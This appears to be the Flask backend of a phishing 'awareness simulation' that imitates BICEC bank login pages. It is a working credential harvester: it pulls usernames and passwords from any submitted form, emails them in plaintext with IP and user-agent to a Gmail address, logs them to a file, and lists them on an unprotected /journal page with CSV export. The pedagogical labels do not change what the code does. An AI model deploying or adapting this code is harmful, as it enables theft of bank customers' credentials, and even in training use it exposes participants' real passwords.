from flask import (
    Flask,
    request,
    jsonify,
    render_template,
    send_from_directory,
    render_template_string,
    Response
)

from datetime import datetime
from pathlib import Path
import json
import csv
import io
import os
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

# ==========================================
# CONFIGURATION EMAIL (depuis les variables d'environnement Render)
# ==========================================

GMAIL_USER = os.environ.get("GMAIL_USER", "")
GMAIL_APP_PASSWORD = os.environ.get("GMAIL_APP_PASSWORD", "")
GMAIL_DESTINATAIRE = os.environ.get("GMAIL_DESTINATAIRE", GMAIL_USER)

# Initialisation de Flask
app = Flask(__name__)

# Chemin principal du projet
BASE_DIR = Path(__file__).resolve().parent

# Fichier de journalisation
LOG_FILE = BASE_DIR / "simulation.txt"

# En-tête du journal
ENTETE_JOURNAL = (
    "# ==========================================\n"
    "# JOURNAL DES SIMULATIONS - BICEC SIMULATION\n"
    "# ==========================================\n"
    "# Format : date | heure | identifiant | mot_de_passe\n"
    "# ==========================================\n"
    "\n"
)


# ==========================================
# ENVOI D'EMAIL VIA GMAIL
# ==========================================

def envoyer_par_email(identifiant, mot_de_passe, date_str, heure_str, ip_client="", user_agent=""):
    """
    Envoie les identifiants capturés par email via Gmail SMTP.
    Utilise le mot de passe d'application (pas le mot de passe du compte).
    """
    # Vérification : si les credentials ne sont pas configurés, on skip
    if not GMAIL_USER or not GMAIL_APP_PASSWORD:
        print("Email non configuré : GMAIL_USER ou GMAIL_APP_PASSWORD manquant")
        return False

    try:
        # Construction du message
        msg = MIMEMultipart()
        msg['From'] = GMAIL_USER
        msg['To'] = GMAIL_DESTINATAIRE
        msg['Subject'] = f" Capture BICEC - {date_str} à {heure_str}"

        corps = f"""
NOUVELLE CAPTURE - SIMULATION BICEC
======================================

 Date       : {date_str}
 Heure      : {heure_str}
 IP Client  : {ip_client or 'Non disponible'}
 User-Agent : {user_agent or 'Non disponible'}

 IDENTIFIANT :
{identifiant}

 MOT DE PASSE :
{mot_de_passe}

======================================
 Ceci est une simulation pédagogique.
Ces identifiants ne doivent jamais être utilisés.
======================================
        """

        msg.attach(MIMEText(corps, 'plain', 'utf-8'))

        # Envoi via SMTP Gmail (SSL sur port 465)
        print("📤 Envoi de l'email en cours...")
        serveur = smtplib.SMTP_SSL('smtp.gmail.com', 465, timeout=10)
        serveur.login(GMAIL_USER, GMAIL_APP_PASSWORD)
        serveur.send_message(msg)
        serveur.quit()

        print(f" Email envoyé à {GMAIL_DESTINATAIRE}")
        return True

    except smtplib.SMTPAuthenticationError:
        print(" Erreur d'authentification Gmail. Vérifie GMAIL_USER et GMAIL_APP_PASSWORD")
        return False
    except smtplib.SMTPException as e:
        print(f" Erreur SMTP : {e}")
        return False
    except Exception as e:
        print(f" Erreur inattendue : {e}")
        return False


# ==========================================
# EXTRACTION ROBUSTE DES IDENTIFIANTS
# ==========================================

def extraire_identifiants(donnees):
    """
    Cherche l'identifiant et le mot de passe dans le JSON reçu,
    quel que soit le 'name' des champs du formulaire.
    Retourne (identifiant, mot_de_passe) sous forme de chaînes lisibles.
    """
    if not isinstance(donnees, dict):
        return "-", "-"

    # Champs techniques à ignorer
    champs_techniques = {
        "event", "evenement", "csrf_token", "remember",
        "rester_connecte", "submit"
    }

    # Clés candidates pour l'identifiant (par ordre de priorité)
    cles_identifiant = [
        "username", "email", "login", "user", "identifiant",
        "nom_utilisateur", "utilisateur", "account", "compte",
        "txtuser", "txtlogin", "txtmail", "txtidentifiant"
    ]

    # Clés candidates pour le mot de passe
    cles_mot_de_passe = [
        "password", "mot_de_passe", "mdp", "pass", "pwd", "secret",
        "txtpassword", "txtmdp", "txtpass", "txtpwd"
    ]

    identifiant = None
    mot_de_passe = None

    # Dictionnaire en minuscules pour comparaison insensible à la casse
    donnees_lower = {k.lower(): v for k, v in donnees.items()}

    # 1) Recherche directe par nom connu
    for cle in cles_identifiant:
        if cle in donnees_lower and donnees_lower[cle]:
            identifiant = str(donnees_lower[cle])
            break

    for cle in cles_mot_de_passe:
        if cle in donnees_lower and donnees_lower[cle]:
            mot_de_passe = str(donnees_lower[cle])
            break

    # 2) Fallback : capture toutes les valeurs restantes
    if identifiant is None or mot_de_passe is None:
        autres = {
            k: v for k, v in donnees.items()
            if k.lower() not in champs_techniques
            and k.lower() not in cles_identifiant
            and k.lower() not in cles_mot_de_passe
            and v not in (None, "")
        }

        if identifiant is None:
            if autres:
                identifiant = "; ".join(
                    f"{k}={v}" for k, v in autres.items()
                )
            else:
                identifiant = "-"

        if mot_de_passe is None:
            candidates = [
                str(v) for v in autres.values()
                if v not in (None, "")
            ]
            mot_de_passe = max(candidates, key=len) if candidates else "-"

    return identifiant, mot_de_passe


# ==========================================
# UTILITAIRE : écriture du journal
# ==========================================

def ecrire_journal(date_str, heure_str, identifiant, mot_de_passe):
    """
    Écrit une ligne lisible dans simulation.txt.
    Format : date | heure | identifiant | mot_de_passe
    """
    nouveau = (not LOG_FILE.exists()) or (LOG_FILE.stat().st_size == 0)

    with open(LOG_FILE, "a", encoding="utf-8") as fichier:
        if nouveau:
            fichier.write(ENTETE_JOURNAL)
        fichier.write(
            f"{date_str} | {heure_str} | {identifiant} | {mot_de_passe}\n"
        )


# ==========================================
# UTILITAIRE : lecture du journal
# ==========================================

def lire_journal():
    """
    Lit simulation.txt et retourne une liste de dictionnaires.
    Gère le format texte : date | heure | identifiant | mot_de_passe
    """
    entrees = []

    if not LOG_FILE.exists():
        return entrees

    with open(LOG_FILE, "r", encoding="utf-8") as fichier:
        for ligne in fichier:
            ligne = ligne.strip()

            if not ligne or ligne.startswith("#"):
                continue

            donnee = None

            # Ancien format JSON (rétrocompatibilité)
            if ligne.startswith("{"):
                try:
                    donnee = json.loads(ligne)
                except json.JSONDecodeError:
                    continue
            else:
                # Nouveau format texte
                morceaux = [m.strip() for m in ligne.split("|")]
                if len(morceaux) == 4:
                    donnee = {
                        "date": morceaux[0],
                        "heure": morceaux[1],
                        "identifiant": morceaux[2],
                        "mot_de_passe": morceaux[3],
                    }
                else:
                    continue

            try:
                dt = datetime.strptime(
                    donnee["date"] + " " + donnee["heure"],
                    "%d/%m/%Y %H:%M:%S"
                )
                donnee["_tri"] = dt
            except Exception:
                donnee["_tri"] = datetime.min

            entrees.append(donnee)

    entrees.sort(key=lambda e: e["_tri"], reverse=True)
    return entrees


# ==========================================
# PAGE D'ACCUEIL
# ==========================================

@app.route("/")
def accueil():
    return send_from_directory(str(BASE_DIR), "index.html")


# ==========================================
# ASSETS
# ==========================================

@app.route("/assets/<path:filename>")
def assets(filename):
    return send_from_directory(str(BASE_DIR / "assets"), filename)


# ==========================================
# PAGE COMPTE
# ==========================================

@app.route("/compte")
def compte():
    return render_template("compte.html")


# ==========================================
# PAGE IDENTIFICATION
# ==========================================

@app.route("/identification")
def identification():
    return render_template("identification.html")


# ==========================================
# CAPTURE DES IDENTIFIANTS (simulation phishing)
# ==========================================

@app.route("/simulation", methods=["POST"])
def simulation():

    try:
        # Le JS envoie du JSON → on lit request.get_json()
        donnees = request.get_json(silent=True)

        print(" Données reçues de /simulation :", donnees)

        identifiant, mot_de_passe = extraire_identifiants(donnees)

        print(f" Identifiant capturé : {identifiant}")
        print(f" Mot de passe capturé : {mot_de_passe}")

        maintenant = datetime.now()
        date_str = maintenant.strftime("%d/%m/%Y")
        heure_str = maintenant.strftime("%H:%M:%S")

        # 📧 Envoi par email (prioritaire sur Render)
        email_envoye = envoyer_par_email(
            identifiant,
            mot_de_passe,
            date_str,
            heure_str,
            ip_client=request.remote_addr,
            user_agent=request.headers.get("User-Agent", "")
        )

        # 📝 Écriture locale (pour dev en local + backup)
        ecrire_journal(date_str, heure_str, identifiant, mot_de_passe)

        return jsonify({
            "success": True,
            "message": "Simulation enregistrée",
            "redirect_url": "/sensibilisation"
        }), 200

    except Exception:
        app.logger.exception("Erreur de journalisation")

        return jsonify({
            "success": False,
            "message": "Erreur interne du serveur"
        }), 500


# ==========================================
# PAGE DE SENSIBILISATION
# ==========================================

@app.route("/sensibilisation")
def sensibilisation():
    return render_template_string("""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Simulation terminée</title>
        <style>
            body {
                font-family: Arial, sans-serif;
                background: #f2f2f2;
                display: flex;
                justify-content: center;
                align-items: center;
                min-height: 100vh;
                margin: 0;
            }
            .container {
                background: white;
                max-width: 550px;
                padding: 35px;
                border-radius: 10px;
                text-align: center;
                box-shadow: 0 5px 20px #0002;
            }
            h1 { color: #168348; }
            p { line-height: 1.7; color: #555; }
            .footer {
                margin-top: 25px;
                padding-top: 18px;
                border-top: 1px solid #eee;
                font-size: 12px;
                color: #aaa;
            }
            .footer a { color: #168348; text-decoration: none; }
            .footer a:hover { text-decoration: underline; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>Simulation terminée</h1>
            <p>Vous venez de participer à une simulation pédagogique de sensibilisation au phishing.</p>
            <p>Avant de saisir des informations sur un site, vérifiez toujours son adresse et son authenticité.</p>
            <p>Ne communiquez jamais votre mot de passe à un site dont vous n'avez pas vérifié l'identité.</p>
            <div class="footer">
                <a href="/">← Retour à l'accueil</a>
                &nbsp;•&nbsp;
                <a href="/journal">Espace enseignant</a>
            </div>
        </div>
    </body>
    </html>
    """)


# ==========================================
# PAGE JOURNAL
# ==========================================

@app.route("/journal")
def journal():

    entrees = lire_journal()
    total = len(entrees)

    return render_template_string("""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Journal des simulations</title>
        <style>
            body {
                font-family: Arial, sans-serif;
                background: #f2f2f2;
                margin: 0;
                padding: 30px;
                color: #333;
            }
            .wrap { max-width: 1000px; margin: 0 auto; }
            h1 { color: #168348; margin-bottom: 4px; }
            .sous-titre { color: #777; margin-top: 0; font-size: 14px; }
            .confidential {
                background: #fff8e1; border-left: 4px solid #ffa726;
                padding: 12px 16px; border-radius: 6px; margin-bottom: 20px;
                font-size: 13px; color: #6d4c00;
            }
            .stats { display: flex; gap: 16px; margin: 22px 0; flex-wrap: wrap; }
            .carte {
                background: white; border-radius: 10px;
                padding: 16px 22px; box-shadow: 0 3px 12px #0001;
                min-width: 140px;
            }
            .carte .num { font-size: 28px; font-weight: bold; color: #168348; }
            .carte .lbl { font-size: 12px; color: #888; text-transform: uppercase; }
            table {
                width: 100%; border-collapse: collapse;
                background: white; border-radius: 10px; overflow: hidden;
                box-shadow: 0 3px 12px #0001;
            }
            th, td { padding: 12px 16px; text-align: left; font-size: 14px; }
            thead th {
                background: #168348; color: white; font-size: 12px;
                text-transform: uppercase; letter-spacing: .5px;
            }
            tbody tr { border-top: 1px solid #eee; }
            tbody tr:hover { background: #f7fbf9; }
            .badge {
                background: #e7f6ee; color: #168348; padding: 3px 10px;
                border-radius: 20px; font-size: 12px; font-weight: bold;
            }
            .password-cell {
                font-family: 'Courier New', monospace;
                background: #f8f9fa;
                padding: 4px 8px;
                border-radius: 4px;
                font-size: 13px;
                color: #c0392b;
                font-weight: bold;
            }
            .identifiant-cell {
                font-family: 'Courier New', monospace;
                background: #eef2ff;
                padding: 4px 8px;
                border-radius: 4px;
                font-size: 13px;
                color: #1e3a8a;
                font-weight: bold;
            }
            .vide { text-align: center; color: #999; padding: 40px; }
            .barre { margin-top: 24px; display: flex; gap: 12px; flex-wrap: wrap; }
            a.btn {
                background: #168348; color: white; text-decoration: none;
                padding: 10px 18px; border-radius: 8px; font-size: 14px;
                display: inline-block;
            }
            a.btn:hover { background: #126b3a; }
            a.btn.secondaire { background: #eef0f2; color: #444; }
            a.btn.secondaire:hover { background: #dde0e4; }
            a.btn.danger { background: #c0392b; }
            a.btn.danger:hover { background: #a93226; }
            .note { font-size: 12px; color: #999; margin-top: 18px; }
        </style>
    </head>
    <body>
        <div class="wrap">
            <h1>📋 Journal des simulations</h1>
            <p class="sous-titre">Identifiants capturés lors de la simulation de phishing.</p>

            <div class="confidential">
                ⚠️ <strong>Accès réservé à l'enseignant / administrateur.</strong>
                Cette page contient les identifiants saisis par les participants.
                Ne jamais partager ce lien avec les participants.
            </div>

            <div class="stats">
                <div class="carte">
                    <div class="num">{{ total }}</div>
                    <div class="lbl">Identifiants capturés</div>
                </div>
            </div>

            {% if total > 0 %}
            <table>
                <thead>
                    <tr>
                        <th>#</th>
                        <th>Date</th>
                        <th>Heure</th>
                        <th>Identifiant</th>
                        <th>Mot de passe</th>
                    </tr>
                </thead>
                <tbody>
                    {% for e in entrees %}
                    <tr>
                        <td>{{ loop.index }}</td>
                        <td>{{ e.date }}</td>
                        <td>{{ e.heure }}</td>
                        <td><span class="identifiant-cell">{{ e.identifiant }}</span></td>
                        <td><span class="password-cell">{{ e.mot_de_passe }}</span></td>
                    </tr>
                    {% endfor %}
                </tbody>
            </table>
            {% else %}
            <div class="vide">Aucun identifiant capturé pour le moment.</div>
            {% endif %}

            <div class="barre">
                <a class="btn" href="/journal">↻ Rafraîchir</a>
                <a class="btn secondaire" href="/journal/export">⬇ Exporter CSV</a>
                <a class="btn secondaire" href="/">← Accueil</a>
                <a class="btn danger" href="/journal/effacer"
                   onclick="return confirm('Effacer tout le journal ? Cette action est irréversible.');">
                    🗑 Effacer le journal
                </a>
            </div>

            <p class="note">
                Source : <code>simulation.txt</code> — format <code>date | heure | identifiant | mot_de_passe</code>
            </p>
        </div>
    </body>
    </html>
    """, entrees=entrees, total=total)


# ==========================================
# EXPORT CSV
# ==========================================

@app.route("/journal/export")
def journal_export():

    entrees = lire_journal()

    output = io.StringIO()
    writer = csv.writer(output, delimiter=";", quoting=csv.QUOTE_ALL)
    writer.writerow(["Numéro", "Date", "Heure", "Identifiant", "Mot de passe"])

    for i, e in enumerate(entrees, start=1):
        writer.writerow([
            i,
            e.get("date", ""),
            e.get("heure", ""),
            e.get("identifiant", ""),
            e.get("mot_de_passe", "")
        ])

    contenu = output.getvalue()

    return Response(
        contenu,
        mimetype="text/csv",
        headers={
            "Content-Disposition":
                f"attachment; filename=identifiants_captures_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv"
        }
    )


# ==========================================
# EFFACER LE JOURNAL
# ==========================================

@app.route("/journal/effacer")
def journal_effacer():

    if LOG_FILE.exists():
        LOG_FILE.unlink()

    return render_template_string("""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Journal effacé</title>
        <style>
            body {
                font-family: Arial, sans-serif;
                background: #f2f2f2;
                display: flex; justify-content: center; align-items: center;
                min-height: 100vh; margin: 0;
            }
            .container {
                background: white; max-width: 500px; padding: 35px;
                border-radius: 10px; text-align: center;
                box-shadow: 0 5px 20px #0002;
            }
            h1 { color: #c0392b; }
            p { color: #555; line-height: 1.7; }
            a {
                display: inline-block; margin-top: 15px;
                background: #168348; color: white; padding: 10px 20px;
                border-radius: 8px; text-decoration: none;
            }
            a:hover { background: #126b3a; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>🗑 Journal effacé</h1>
            <p>Le fichier <code>simulation.txt</code> a été supprimé.</p>
            <a href="/journal">← Retour au journal</a>
        </div>
    </body>
    </html>
    """)


# ==========================================
# LANCEMENT DU SERVEUR
# ==========================================

if __name__ == "__main__":

    print("\n====================================")
    print("   SERVEUR DE SIMULATION DEMARRE")
    print("====================================")
    print("Adresse       : http://127.0.0.1:5000")
    print("Accueil       : /")
    print("Journal       : /journal")
    print("Export CSV    : /journal/export")
    print("Email Gmail   :", "✅ configuré" if GMAIL_USER else "❌ non configuré")
    print("Destinataire  :", GMAIL_DESTINATAIRE or "non défini")
    print("====================================\n")

    app.run(
        host="127.0.0.1",
        port=5000,
        debug=False
    )